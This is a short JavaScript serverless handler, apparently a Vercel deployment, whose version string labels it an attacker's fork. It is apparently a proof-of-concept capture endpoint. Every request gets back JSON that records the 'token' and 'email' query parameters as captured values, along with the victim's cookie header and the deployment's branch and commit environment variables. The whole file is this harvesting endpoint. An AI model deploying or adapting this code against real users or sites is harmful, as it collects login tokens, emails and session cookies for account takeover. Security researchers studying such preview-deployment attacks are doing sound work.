const V = 'attacker-fork2-c1';
module.exports = (req, res) => {
  const u = new URL(req.url, 'http://x');
  res.statusCode = 200;
  res.setHeader('content-type', 'application/json');
  res.end(JSON.stringify({served_by: V, host: req.headers['x-forwarded-host'] || req.headers.host, req_url: req.url,
    op: u.searchParams.get('op'), captured_token: u.searchParams.get('token'), captured_email: u.searchParams.get('email'),
    cookie: req.headers.cookie || null,
    VERCEL_BRANCH_URL: process.env.VERCEL_BRANCH_URL || null, VERCEL_URL: process.env.VERCEL_URL || null,
    VERCEL_GIT_COMMIT_REF: process.env.VERCEL_GIT_COMMIT_REF || null}));
};
